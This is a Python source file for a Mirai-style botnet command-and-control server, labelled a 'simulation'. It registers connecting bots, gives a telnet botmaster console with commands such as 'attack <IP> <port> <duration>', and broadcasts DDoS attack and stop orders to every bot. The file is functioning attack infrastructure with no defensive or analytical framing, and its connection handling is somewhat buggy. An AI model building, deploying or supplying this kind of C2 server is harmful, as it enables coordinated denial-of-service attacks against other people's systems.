#!/usr/bin/env python3
"""
Simple C2 (Command & Control) Server for Mirai Botnet Simulation
No API key required - Simple telnet login
"""

import socket
import threading
import time
import subprocess

# Configuration
C2_HOST = "0.0.0.0"
C2_PORT = 101

# Bot management
connected_bots = []
attack_active = False
attack_target = ""
attack_port = 0
attack_duration = 0

def broadcast_command(command):
    """Send command to all connected bots"""
    global connected_bots
    for bot in connected_bots:
        try:
            bot.send(f"{command}\n".encode())
        except:
            connected_bots.remove(bot)

def handle_bot(client_socket, address):
    """Handle incoming bot connections"""
    global connected_bots, attack_active, attack_target, attack_port, attack_duration
    
    print(f"[BOT] New bot connected from {address}")
    client_socket.send(b"Bot connected to C2 server\n")
    
    # Add to bot list
    connected_bots.append(client_socket)
    
    if attack_active:
        remaining = attack_duration - (time.time() - attack_start_time)
        if remaining > 0:
            client_socket.send(f"ATTACK_RUNNING:{attack_target}:{attack_port}:{int(remaining)}\n".encode())
    
    while True:
        try:
            data = client_socket.recv(1024)
            if not data:
                break
            message = data.decode().strip()
            if message == "PONG":
                pass 
        except:
            break
    

    if client_socket in connected_bots:
        connected_bots.remove(client_socket)
    client_socket.close()
    print(f"[BOT] Bot from {address} disconnected. Total bots: {len(connected_bots)}")

def launch_attack(target, port, duration):
    """Launch attack command to all bots"""
    global attack_active, attack_start_time, attack_target, attack_port, attack_duration
    
    print(f"\n[!] LAUNCHING ATTACK: {target}:{port} for {duration} seconds")
    
    attack_active = True
    attack_start_time = time.time()
    attack_target = target
    attack_port = port
    attack_duration = duration
    
    # Send attack command to all connected bots
    command = f"ATTACK:{target}:{port}:{duration}"
    broadcast_command(command)
    
    # Wait for attack duration
    time.sleep(duration)
    
    # Stop attack
    attack_active = False
    broadcast_command("STOP")
    print(f"[!] Attack finished. {duration} seconds completed.\n")

def handle_admin(client_socket, address):
    """Handle admin (botmaster) connections via telnet"""
    global connected_bots, attack_active, attack_target, attack_port, attack_duration
    
    print(f"[ADMIN] Botmaster connected from {address}")
    
    # Send welcome banner
    banner = """
╔═══════════════════════════════════════════════════════════╗
║     MIRAI C2 SERVER - Botnet Command & Control           ║
║                    Type 'help' for commands              ║
╚═══════════════════════════════════════════════════════════╝
"""
    client_socket.send(banner.encode())
    
    while True:
        client_socket.send(b"\nroot@botnet# ")
        try:
            command = client_socket.recv(1024).decode().strip().lower()
        except:
            break
        
        if command == "help":
            help_text = """
Available commands:
----------------------------------------------------------------
help                    - Show this help menu
bots                    - List connected bots
attack <IP> <port> <duration> - Launch DDoS attack
stop                    - Stop all running attacks
status                  - Show current attack status
exit                    - Disconnect from C2 server
----------------------------------------------------------------
"""
            client_socket.send(help_text.encode())
        
        elif command == "bots":
            client_socket.send(f"\nConnected bots: {len(connected_bots)}\n".encode())
            for i, bot in enumerate(connected_bots):
                client_socket.send(f"  Bot {i+1}: Connected\n".encode())
        
        elif command.startswith("attack"):
            parts = command.split()
            if len(parts) == 4:
                _, target, port, duration = parts
                try:
                    port = int(port)
                    duration = int(duration)
                    client_socket.send(f"\n[!] Launching attack on {target}:{port} for {duration} seconds...\n".encode())
                    # Launch attack in a separate thread
                    attack_thread = threading.Thread(target=launch_attack, args=(target, port, duration))
                    attack_thread.daemon = True
                    attack_thread.start()
                except ValueError:
                    client_socket.send(b"\n[!] Error: Port and duration must be numbers\n")
            else:
                client_socket.send(b"\n[!] Usage: attack <IP> <port> <duration>\n")
        
        elif command == "stop":
            if attack_active:
                broadcast_command("STOP")
                attack_active = False
                client_socket.send(b"\n[!] Attack stopped by botmaster\n")
            else:
                client_socket.send(b"\n[!] No active attack to stop\n")
        
        elif command == "status":
            if attack_active:
                elapsed = int(time.time() - attack_start_time)
                remaining = attack_duration - elapsed
                client_socket.send(f"\n[!] ATTACK ACTIVE: {attack_target}:{attack_port}\n".encode())
                client_socket.send(f"[!] Time remaining: {remaining} seconds\n".encode())
            else:
                client_socket.send(b"\n[!] No active attack\n")
        
        elif command == "exit":
            client_socket.send(b"\n[!] Disconnecting...\n")
            break
        
        elif command == "":
            pass
        
        else:
            client_socket.send(b"\n[!] Unknown command. Type 'help'\n")
    
    client_socket.close()
    print(f"[ADMIN] Botmaster disconnected")

def main():
    """Main C2 server function"""
    
    print("""
╔═══════════════════════════════════════════════════════════╗
║     MIRAI C2 SERVER - Command & Control                  ║
║     Listening for:                                       ║
║       - Bot connections (automatically handled)          ║
║       - Admin connections (telnet on port 101)          ║
╚═══════════════════════════════════════════════════════════╝
""")
    
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind((C2_HOST, C2_PORT))
    server.listen(5)
    
    print(f"[+] C2 Server listening on port {C2_PORT}")
    print(f"[+] Connect as botmaster: telnet {C2_HOST} {C2_PORT}")
    print(f"[+] Waiting for connections...\n")
    
    while True:
        try:
            client_socket, address = server.accept()
            

            try:
                client_socket.settimeout(2)
                first_data = client_socket.recv(1024)
                client_socket.settimeout(None)
                
                if first_data:
                    message = first_data.decode().strip().lower()
                    if message == "bot_register":
                        threading.Thread(target=handle_bot, args=(client_socket, address), daemon=True).start()
                    else:

                        new_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        client_socket.close()
                        client_socket, address = server.accept()
                        threading.Thread(target=handle_admin, args=(client_socket, address), daemon=True).start()
            except:
                client_socket.settimeout(None)
                threading.Thread(target=handle_admin, args=(client_socket, address), daemon=True).start()
                
        except KeyboardInterrupt:
            print("\n[!] Shutting down C2 server...")
            break
    
    server.close()

if __name__ == "__main__":
    main()
